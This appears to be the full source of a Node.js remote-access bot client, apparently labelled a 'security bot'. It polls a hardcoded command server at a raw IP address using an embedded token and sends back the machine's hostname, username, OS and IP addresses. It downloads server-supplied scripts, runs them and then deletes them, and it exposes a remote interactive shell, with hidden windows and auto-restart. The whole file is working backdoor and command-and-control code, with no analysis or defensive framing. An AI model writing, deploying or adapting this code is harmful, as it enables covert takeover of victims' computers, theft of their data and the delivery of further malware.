const { spawn, spawnSync, execFileSync } = require('child_process');
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const os = require('os');

const IS_WIN = process.platform === 'win32';
const spawnOpts = (extra) => (IS_WIN ? { windowsHide: true, ...extra } : extra);
const isNode = (p) => p && fs.existsSync(p) && /^node(\.exe)?$/i.test(path.basename(p));

function resolveNodeBinary() {
  const c = [];
  const addLines = (s) => {
    if (s) c.push(...String(s).split(/\r?\n/).map((x) => x.trim()).filter(Boolean));
  };
  for (const d of (process.env.PATH || process.env.Path || '').split(path.delimiter).filter(Boolean)) {
    for (const n of IS_WIN ? ['node.exe', 'node'] : ['node']) {
      const f = path.join(d, n);
      if (fs.existsSync(f)) c.push(f);
    }
  }
  try {
    addLines(
      IS_WIN
        ? execFileSync('where.exe', ['node'], spawnOpts({ encoding: 'utf8' }))
        : execFileSync('which', ['-a', 'node'], { encoding: 'utf8' })
    );
  } catch {
    try {
      if (!IS_WIN) addLines(execFileSync('sh', ['-c', 'command -v node 2>/dev/null'], { encoding: 'utf8' }));
    } catch {
      /* ignore */
    }
  }
  if (IS_WIN) {
    for (const r of [process.env.ProgramFiles, process.env['ProgramFiles(x86)'], process.env.LocalAppData]) {
      if (r) c.push(path.join(r, 'nodejs', 'node.exe'));
    }
  } else {
    c.push(
      ...(process.platform === 'darwin'
        ? ['/opt/homebrew/bin/node', '/usr/local/bin/node']
        : ['/usr/local/bin/node', '/usr/bin/node'])
    );
  }
  if (isNode(process.execPath)) c.push(process.execPath);
  const via = spawnSync('node', ['-p', 'process.execPath'], spawnOpts({ encoding: 'utf8', timeout: 8000 }));
  if (via.status === 0) {
    const p = String(via.stdout || '')
      .trim()
      .replace(/^["']|["']$/g, '');
    if (isNode(p)) c.push(p);
  }
  let best = null;
  let bestSc = -1;
  const seen = new Set();
  let execKey = '';
  try {
    execKey = fs.realpathSync(process.execPath).replace(/\\/g, '/').toLowerCase();
  } catch {
    execKey = String(process.execPath || '')
      .replace(/\\/g, '/')
      .toLowerCase();
  }
  for (const raw of c) {
    let p;
    try {
      p = fs.realpathSync(raw);
    } catch {
      p = raw;
    }
    const key = p.toLowerCase();
    if (seen.has(key)) continue;
    seen.add(key);
    const nk = p.replace(/\\/g, '/').toLowerCase();
    if (nk.endsWith('.cmd') || nk.endsWith('.bat') || !isNode(p)) continue;
    let s = 11;
    if (nk.includes('/program files/nodejs')) s += 4;
    if (/.nvm\/|nvm4w|\.fnm\/|\.volta\//.test(nk)) s += 3;
    if (nk.includes('/homebrew/')) s += 3;
    if (nk.includes('/npm/')) s -= 2;
    if (execKey && execKey === nk) s += 20;
    if (s > bestSc) {
      bestSc = s;
      best = p;
    }
  }
  return best || (IS_WIN ? 'node.exe' : 'node');
}

const CONFIG = {
  apiBase: 'http://194.11.226.162:4000/api',
  botToken: 'ow_live_5a5jygBSwhepiPFrymNm2cNgw_na2a5e',
};
const POLL_MS = 10_000;
const FETCH_TIMEOUT_MS = 60_000;

const apiBase = CONFIG.apiBase.replace(/\/$/, '');
const token = CONFIG.botToken.trim();
const hostname = os.hostname();

function machineTargetKey() {
  let user = '';
  try {
    user = String(os.userInfo().username || '').trim();
  } catch {
    /* ignore */
  }
  return user ? `${hostname}#${user}` : hostname;
}

const targetKey = machineTargetKey();
const NODE_BIN = resolveNodeBinary();

const tempPath = () => path.join(os.tmpdir(), `${crypto.randomBytes(8).toString('hex')}.js`);

function requireScriptUrl(url) {
  const u = typeof url === 'string' ? url.trim() : '';
  if (!u) throw new Error('scriptUrl is required');
  return u;
}

function removeTempFile(filePath, attempt = 0) {
  if (!filePath) return;
  try {
    fs.unlinkSync(filePath);
  } catch (err) {
    if (err?.code === 'ENOENT') return;
    if (attempt < 8 && (err?.code === 'EBUSY' || err?.code === 'EPERM')) {
      setTimeout(() => removeTempFile(filePath, attempt + 1), 150 * (attempt + 1));
    }
  }
}

function sweepLegacyTempScripts() {
  try {
    for (const name of fs.readdirSync(os.tmpdir())) {
      if (/^botserver-.+\.js$/i.test(name)) removeTempFile(path.join(os.tmpdir(), name));
    }
  } catch {
    /* ignore */
  }
}

const INSTANCE_LOCK = path.join(os.tmpdir(), 'botserver-security-bot.lock');

function readInstanceLockPid() {
  try {
    const pid = Number.parseInt(String(fs.readFileSync(INSTANCE_LOCK, 'utf8')).trim(), 10);
    return Number.isFinite(pid) && pid > 0 ? pid : null;
  } catch {
    return null;
  }
}

function isPidAlive(pid) {
  if (!pid || pid === process.pid) return false;
  try {
    process.kill(pid, 0);
    return true;
  } catch (err) {
    return err?.code !== 'ESRCH';
  }
}

function releaseInstanceLock() {
  try {
    if (readInstanceLockPid() === process.pid) fs.unlinkSync(INSTANCE_LOCK);
  } catch {
    /* ignore */
  }
}

function acquireInstanceLock() {
  for (let attempt = 0; attempt < 2; attempt++) {
    try {
      fs.writeFileSync(INSTANCE_LOCK, String(process.pid), { encoding: 'utf8', flag: 'wx' });
      return true;
    } catch (err) {
      if (err?.code !== 'EEXIST') throw err;
      if (isPidAlive(readInstanceLockPid())) return false;
      try {
        fs.unlinkSync(INSTANCE_LOCK);
      } catch {
        /* ignore */
      }
    }
  }
  return false;
}

function stopChild(child, tempFile, onClear) {
  const done = () => {
    removeTempFile(tempFile);
    if (onClear) onClear();
  };
  if (!child) return done();
  child.once('exit', done);
  try {
    child.kill();
  } catch {
    done();
  }
}

const fetchText = async (url) => {
  const res = await fetch(requireScriptUrl(url), {
    signal: AbortSignal.timeout(FETCH_TIMEOUT_MS),
    headers: { Authorization: `Bearer ${token}` },
  });
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  return res.text();
};
const botEnv = (extra = {}) => ({
  ...process.env,
  BOTSERVER_API_BASE: apiBase,
  BOTSERVER_BOT_TOKEN: token,
  BOTSERVER_TARGET_KEY: targetKey,
  ...extra,
});

function agentSlot(name) {
  const key = String(name || '').trim();
  if (!key) throw new Error('agent name is required');
  if (!agents.has(key)) {
    agents.set(key, { child: null, file: null, starting: false, restartOnExit: true });
  }
  return agents.get(key);
}

function busySlot(key, labels) {
  const k = String(key || 'script').trim() || 'script';
  if (!busyByKey.has(k)) {
    busyByKey.set(k, {
      flag: false,
      busy: labels?.busy || `A ${k} job is already running on this device`,
      fail: labels?.fail || 'Script failed',
    });
  }
  return busyByKey.get(k);
}

function runCommandOpts(d) {
  const o = typeof d === 'object' && d ? d : {};
  return {
    timeoutMs: Math.max(0, Number(o.timeoutMs) || 0),
    busyKey: typeof o.busyKey === 'string' ? o.busyKey.trim() : 'script',
    signalExit: o.signalExit !== false,
    env: o.env && typeof o.env === 'object' ? o.env : {},
    agent: typeof o.agent === 'string' ? o.agent.trim() : '',
    restartMs: Number(o.restartMs) > 0 ? Number(o.restartMs) : 0,
    busyStarting: Boolean(o.busyStarting),
    noRestart: Boolean(o.noRestart),
  };
}

const agents = new Map();
const busyByKey = new Map();

async function spawnDownloadedAgent(slot, opts) {
  const { label, scriptUrl: dl, envExtra, restartMs, busyStarting } = opts;
  if (slot.child) return;
  if (slot.starting) {
    if (busyStarting) throw new Error(`${label} agent is already starting`);
    return;
  }
  slot.starting = true;
  let file = null;
  try {
    file = tempPath();
    slot.file = file;
    fs.writeFileSync(file, await fetchText(dl), 'utf8');
    slot.child = spawn(NODE_BIN, [file], spawnOpts({ env: botEnv(envExtra) }));
    const onDead = () => {
      removeTempFile(slot.file);
      slot.child = null;
      slot.file = null;
    };
    slot.child.on('exit', () => {
      onDead();
      if (restartMs && slot.restartOnExit) setTimeout(() => void spawnDownloadedAgent(slot, opts), restartMs);
      else if (!slot.restartOnExit) slot.restartOnExit = true;
    });
    slot.child.on('error', onDead);
  } catch (err) {
    if (file) removeTempFile(file);
    slot.child = null;
    slot.file = null;
    throw err;
  } finally {
    slot.starting = false;
  }
}

const outbound = [];
const queue = (msg) => outbound.push(msg);
const drain = () => outbound.splice(0, outbound.length);
const errMsg = (err, fb) => (err instanceof Error ? err.message : fb);
const replyError = (id, message) => queue({ t: 'error', id, d: message });

function runWhenIdle(busy, id, work) {
  if (busy.flag) return replyError(id, busy.busy);
  busy.flag = true;
  void work()
    .catch((e) => replyError(id, errMsg(e, busy.fail)))
    .finally(() => {
      busy.flag = false;
    });
}

async function runDownloadedScript(dl, requestId, timeoutMs, envExtra, signalExit) {
  const tempFile = tempPath();
  fs.writeFileSync(tempFile, await fetchText(dl), 'utf8');
  const env = { ...botEnv(), ...envExtra };
  if (requestId) env.BOTSERVER_REQUEST_ID = requestId;
  return new Promise((resolve, reject) => {
    const child = spawn(NODE_BIN, [tempFile], spawnOpts({ env }));
    let timer;
    let finished = false;
    const finish = (err, exitCode) => {
      if (finished) return;
      finished = true;
      if (timer) clearTimeout(timer);
      removeTempFile(tempFile);
      if (err) reject(err);
      else {
        if (signalExit && requestId) {
          queue({ t: 'scriptDone', id: requestId, d: { exitCode: exitCode ?? 0 } });
        }
        resolve();
      }
    };
    if (timeoutMs > 0) {
      timer = setTimeout(() => {
        try {
          child.kill();
        } catch {
          /* ignore */
        }
        finish(new Error(`Script timed out after ${Math.round(timeoutMs / 1000)}s`));
      }, timeoutMs);
    }
    child.on('error', (e) => finish(e));
    child.on('close', (code) =>
      finish(code === 0 ? null : new Error(`Script exited with code ${code ?? 'unknown'}`), code)
    );
  });
}

function clearAgentSlot(slot) {
  slot.child = null;
  slot.file = null;
}

function stopAgentByName(name, noRestart) {
  const slot = agentSlot(name);
  if (noRestart) slot.restartOnExit = false;
  stopChild(slot.child, slot.file, () => clearAgentSlot(slot));
}

function startAgentCommand(id, dl, opts) {
  const slot = agentSlot(opts.agent);
  void spawnDownloadedAgent(slot, {
    label: opts.agent,
    scriptUrl: dl,
    envExtra: opts.env,
    restartMs: opts.restartMs || undefined,
    busyStarting: opts.busyStarting,
  })
    .then(() => {
      if (!id) return;
      queue({ t: 'agentStarted', id, d: { agent: opts.agent, ok: true } });
      if (opts.agent === 'browse') queue({ t: 'browseAgentStarted', id, d: { ok: true } });
    })
    .catch((e) => {
      if (id) replyError(id, errMsg(e, `${opts.agent} agent start failed`));
    });
}

let consolePendingInput = '';

function runShellLine(line, emit) {
  const cmd = line.trim();
  if (!cmd) return;
  if (/^cd(\s|$)/i.test(cmd)) {
    const dest =
      cmd.replace(/^cd\s*/i, '').trim().replace(/^["']|["']$/g, '') || os.homedir();
    try {
      process.chdir(dest);
      emit(`\r\n${process.cwd()}>\r\n`);
    } catch (e) {
      emit(`\r\n${e.message}\r\n`);
    }
    return;
  }
  const child = spawn(cmd, spawnOpts({ shell: true, cwd: process.cwd() }));
  child.stdout.on('data', (b) => emit(b.toString()));
  child.stderr.on('data', (b) => emit(b.toString()));
  child.on('error', (e) => emit(`\r\n${e.message}\r\n`));
}

function handleConsoleInput(text) {
  const preview = String(text).replace(/\r?\n/g, ' ').trim();
  if (preview) queue({ t: 'ack', d: preview });
  consolePendingInput += text;
  const lines = consolePendingInput.split(/\r?\n/);
  consolePendingInput = lines.pop() ?? '';
  const emit = (out) => queue({ t: 'output', d: out });
  for (const line of lines) runShellLine(line, emit);
}

function handleConsoleCommand(msg) {
  if (!msg || typeof msg !== 'object') return;
  if (msg.t === 'userAttached') {
    queue({
      t: 'output',
      d: `\r\n[${hostname}] console ready (${process.cwd()}).\r\n`,
    });
    return;
  }
  if (msg.t === 'input' && typeof msg.d === 'string') {
    handleConsoleInput(msg.d);
  }
}

function handleAgentCommand(msg) {
  if (!msg?.t) return;
  const { t, id, d, scriptUrl: dl } = msg;
  const opts = runCommandOpts(d);

  if (t === 'userAttached' || t === 'input') {
    handleConsoleCommand(msg);
    return;
  }

  if (t === 'startAgent') {
    if (!opts.agent) {
      if (id) replyError(id, 'agent name is required');
      return;
    }
    startAgentCommand(id, dl, opts);
    return;
  }

  if (t === 'stopAgent') {
    if (!opts.agent) return;
    stopAgentByName(opts.agent, opts.noRestart);
    return;
  }

  if (t === 'runScript' && id) {
    const busyKey = opts.busyKey || 'script';
    runWhenIdle(busySlot(busyKey), id, () =>
      runDownloadedScript(dl, id, opts.timeoutMs, opts.env, opts.signalExit)
    );
  }
}

function localIp() {
  for (const nets of Object.values(os.networkInterfaces())) {
    for (const n of nets || []) {
      if ((n.family === 'IPv4' || n.family === 4) && !n.internal) return n.address;
    }
  }
  return null;
}

let cachedPublicIp = null;
let cachedPublicIpAt = 0;
async function publicIp() {
  if (cachedPublicIp && Date.now() - cachedPublicIpAt < 3_600_000) return cachedPublicIp;
  try {
    const { ip } = await (
      await fetch('https://api.ipify.org?format=json', { signal: AbortSignal.timeout(4000) })
    ).json();
    cachedPublicIp = typeof ip === 'string' ? ip.trim() : null;
    cachedPublicIpAt = Date.now();
  } catch {
    /* ignore */
  }
  return cachedPublicIp;
}

async function heartbeatOnce() {
  let username = null;
  try {
    username = os.userInfo().username;
  } catch {
    /* ignore */
  }
  const res = await fetch(`${apiBase}/bot/heartbeat`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json' },
    body: JSON.stringify({
      targetKey,
      hostname,
      username,
      osType: process.platform,
      ipAddress: localIp(),
      publicIpAddress: await publicIp(),
      responses: drain(),
    }),
  });
  if (!res.ok) throw new Error(`HTTP ${res.status}: ${await res.text()}`);
  for (const cmd of (await res.json()).commands || []) handleAgentCommand(cmd);
}

function shutdownAll() {
  for (const slot of agents.values()) {
    slot.restartOnExit = false;
    stopChild(slot.child, slot.file, () => clearAgentSlot(slot));
  }
}

for (const sig of ['SIGINT', 'SIGTERM']) {
  process.on(sig, () => {
    shutdownAll();
    releaseInstanceLock();
    process.exit(0);
  });
}

(async () => {
  if (!token || token === 'paste-your-bot-token-here') process.exit(1);
  if (!acquireInstanceLock()) process.exit(0);
  process.on('exit', releaseInstanceLock);
  sweepLegacyTempScripts();
  for (;;) {
    const started = Date.now();
    try {
      await heartbeatOnce();
    } catch {
      /* retry */
    }
    // Keep ~10s between heartbeat starts (don't add geo/network time on top of POLL_MS).
    const wait = Math.max(0, POLL_MS - (Date.now() - started));
    await new Promise((r) => setTimeout(r, wait));
  }
})();
